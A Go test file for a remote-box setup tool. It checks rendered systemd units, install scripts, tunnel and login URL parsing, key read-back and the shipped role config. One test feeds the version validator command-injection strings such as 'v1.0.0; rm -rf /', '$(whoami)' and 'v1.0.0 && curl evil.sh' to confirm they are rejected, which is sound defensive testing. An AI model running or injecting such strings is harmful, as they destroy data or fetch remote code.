package setuptool

// Tests for the text setup ships to a box (systemd units, shell scripts, login
// guidance), reading cbx and cloudflared output back, and the shipped config.

import (
	"bytes"
	"path/filepath"
	"strings"
	"testing"
	"text/template"

	"github.com/vutran1710/claudebox/internal/boxconfig"
)

// Real cloudflared output: a simplified fixture passes while wrong about the shape.
const cloudflaredLog = `Jan 02 15:04:05 box cloudflared[123]: 2026-01-02T15:04:05Z INF Requesting new quick Tunnel on trycloudflare.com...
Jan 02 15:04:07 box cloudflared[123]: 2026-01-02T15:04:07Z INF +----------------------------------------------------------+
Jan 02 15:04:07 box cloudflared[123]: 2026-01-02T15:04:07Z INF |  Your quick Tunnel has been created! Visit it at         |
Jan 02 15:04:07 box cloudflared[123]: 2026-01-02T15:04:07Z INF |  https://calm-river-fox-1234.trycloudflare.com           |
Jan 02 15:04:07 box cloudflared[123]: 2026-01-02T15:04:07Z INF +----------------------------------------------------------+`

func render(t *testing.T, src string, data any) string {
	t.Helper()
	var b bytes.Buffer
	if err := template.Must(template.New("unit").Parse(src)).Execute(&b, data); err != nil {
		t.Fatalf("Execute: %v", err)
	}
	return b.String()
}

func target(t *testing.T, host, user string) Target {
	t.Helper()
	tg, err := NewTarget(host, user)
	if err != nil {
		t.Fatalf("NewTarget(%q, %q): %v", host, user, err)
	}
	return tg
}

type unitData struct{ Addr, User, Home string }

// systemd refuses a unit it does not understand only when it starts, long after
// setup reported success.
func TestShippedText(t *testing.T) {
	cases := []struct {
		name       string
		text       string
		has, lacks []string
	}{
		{"unit", render(t, unitTemplate, unitData{"127.0.0.1:8091", "root", "/root"}),
			[]string{"127.0.0.1:8091", "User=root", "HOME=/root"}, []string{"{{"}},
		{"default unit", render(t, unitTemplate, unitData{DefaultAPIAddr, "root", "/root"}),
			[]string{
				"KillMode=control-group", // a restart must not orphan a claude -p still writing its transcript
				"Restart=on-failure", "WantedBy=multi-user.target",
				"Type=simple", "127.0.0.1",
			},
			[]string{"--detach"}}, // a forking server under Type=simple is reaped when its parent exits
		{"tunnel unit", render(t, tunnelUnitTemplate, struct{ Addr string }{DefaultAPIAddr}),
			[]string{"--url http://" + DefaultAPIAddr, "Requires=cbx-api.service"}, []string{"{{"}},
		// swallowing the failure reported a working tunnel as one that never started
		{"tunnel log script", tunnelLogScript, nil, []string{"|| true", "2>/dev/null"}},
		// under sudo uv lands in root's home, out of reach of the ssh user
		{"uv install script", uvInstallScript, []string{"astral.sh/uv/install.sh", "command -v uv"}, []string{"sudo"}},
		{"uv link script", uvLinkScript("/home/box/.local/bin/uv"),
			[]string{"/usr/local/bin/uv", "test -x /usr/local/bin/uv"}, nil},
		// --claudeai bills the subscription; the fifo holds stdin open until the code is pasted
		{"claude login", claudeLoginStart, []string{"claude auth login", "--claudeai", "mkfifo", "sleep 1800"}, nil},
		{"login guidance", LoginGuidance, []string{"URL", "code"}, []string{"/login", "Ctrl-D", "Press Enter"}},
		{"system packages check", checkSource, []string{"tmux", "git", "jq"}, nil},
		{"forward command", ForwardCommand(target(t, "203.0.113.9", "root"), "127.0.0.1:8091"),
			[]string{"-L 8091:localhost:8091", "root@203.0.113.9"}, nil},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			for _, want := range c.has {
				if !strings.Contains(c.text, want) {
					t.Errorf("missing %q:\n%s", want, c.text)
				}
			}
			for _, unwanted := range c.lacks {
				if strings.Contains(c.text, unwanted) {
					t.Errorf("carries %q:\n%s", unwanted, c.text)
				}
			}
		})
	}
}

func TestFindURL(t *testing.T) {
	const login = "https://claude.com/cai/oauth/authorize?code=true&client_id=abc&state=xyz"
	cases := []struct {
		name, in, want string
		find           func(string) string
	}{
		{"cloudflared output", cloudflaredLog, "https://calm-river-fox-1234.trycloudflare.com", FindTunnelURL},
		// a restarted tunnel leaves its dead hostname in the journal
		{"the most recent tunnel",
			cloudflaredLog + "\nJan 02 16:00:00 box cloudflared[999]: INF |  https://new-hostname-5678.trycloudflare.com  |",
			"https://new-hostname-5678.trycloudflare.com", FindTunnelURL},
		{"no tunnel yet", "INF Requesting new quick Tunnel...\nINF connecting", "", FindTunnelURL},
		// Claude Code wraps the URL in an OSC-8 hyperlink escape
		{"login through terminal escapes", "Opening browser to sign in…\nIf the browser didn't open, visit: \x1b]8;;" +
			login + "\x07" + login + "\x1b]8;;\x07\nPaste code here if prompted > ", login, FindLoginURL},
		{"no login yet", "nothing here yet", "", FindLoginURL},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			if got := c.find(c.in); got != c.want {
				t.Errorf("found %q in %q, want %q", got, c.in, c.want)
			}
		})
	}
}

// The version reaches a URL inside a remote shell, so anything but a tag is
// refused before any ssh is attempted.
func TestFetchCBXVersion(t *testing.T) {
	cases := []struct {
		version string
		valid   bool
	}{
		{"v0.8.0", true}, {"0.8.0", true}, {"v1.2.3-rc1", true},
		{"v1.0.0; rm -rf /", false}, {"$(whoami)", false}, {"../../../etc/passwd", false},
		{"-v1.0.0", false}, {"v1.0.0 && curl evil.sh", false}, {"`id`", false},
	}
	for _, c := range cases {
		t.Run(c.version, func(t *testing.T) {
			if c.valid {
				if !releaseTag.MatchString(c.version) {
					t.Errorf("tag %q rejected", c.version)
				}
			} else if _, err := FetchCBX(Target{User: "root", Host: "203.0.113.9"}, c.version); err == nil || !strings.Contains(err.Error(), "invalid version") {
				t.Errorf("version %q: err = %v, want invalid version", c.version, err)
			}
		})
	}
}

func TestReadBack(t *testing.T) {
	type row struct {
		name, got, want string
		ok, wantOK      bool
	}
	key := func(name, listing, want string, wantOK bool) row {
		got, ok := firstKey(listing)
		return row{name, got, want, ok, wantOK}
	}
	facts := "addr\thttp://127.0.0.1:8091\nkey\tcbx_live_abc\npid\t42\n"
	fact := func(name, fact, want string, wantOK bool) row {
		got, err := parseFact(facts, fact)
		return row{name, got, want, err == nil, wantOK}
	}
	cases := []row{
		fact("a fact cbx printed", "key", "cbx_live_abc", true),
		fact("a fact cbx did not print", "absent", "", false),
		key("a populated listing", "backend\tcbx_live_abc\treporter\t2026-09-24\n", "cbx_live_abc", true),
		key("several keys, the first usable one", "a\tcbx_live_one\nb\tcbx_live_two\n", "cbx_live_one", true),
		// no keys is the ordinary state of a box being set up, not a failure
		key("a box with none", "", "", false),
		key("headers but no rows", "label\tvalue\trole\n", "", false),
		// `api-key add` prints the whole record; only the key belongs in the field
		key("an issued key record", "label\tsetup\nrole\treporter\nkey\tcbx_live_abc123\n", "cbx_live_abc123", true),
		// the last line is what the installed binary reported, not what was asked for
		{"the version cbx reported", lastLine("downloading...\ninstalling\ncbx version 0.9.0\n"), "cbx version 0.9.0", true, true},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			if c.ok != c.wantOK || c.got != c.want {
				t.Errorf("got %q, %v; want %q, %v", c.got, c.ok, c.want, c.wantOK)
			}
		})
	}
}

func TestShippedConfig(t *testing.T) {
	// boxconfig.Default() is what UploadCommandSpec sends; a box must be able to load it.
	cfg, err := boxconfig.Parse(boxconfig.Default())
	if err != nil {
		t.Fatalf("the config shipped to boxes does not parse: %v", err)
	}
	if len(cfg.Roles) == 0 || len(cfg.Commands) == 0 {
		t.Errorf("the shipped config is missing a section: %d roles, %d commands", len(cfg.Roles), len(cfg.Commands))
	}
	// Least privilege that still works: an unrestricted default makes roles opt-in.
	if role, err := cfg.Role(DefaultRole); DefaultRole == "" || err != nil {
		t.Errorf("the shipped config does not define the default role %q: %v", DefaultRole, err)
	} else if len(role.Deny) == 0 {
		t.Errorf("%q denies nothing, so setup would hand out an unrestricted key", DefaultRole)
	}
	// A box given the legacy commands.yaml loses its upload to the first PUT /commands.
	if got := ConfigPath("/home/box"); got != "/home/box/.config/cbx/cbx.yaml" {
		t.Errorf("ConfigPath() = %q", got)
	}
	if LegacyConfigPath("/home/box") == ConfigPath("/home/box") {
		t.Error("the legacy path is not distinguishable, so an older box cannot be detected")
	}
	if ConfigName != filepath.Base(boxconfig.DefaultPath()) {
		t.Errorf("ConfigName = %q but the server reads %q", ConfigName, boxconfig.DefaultPath())
	}
}
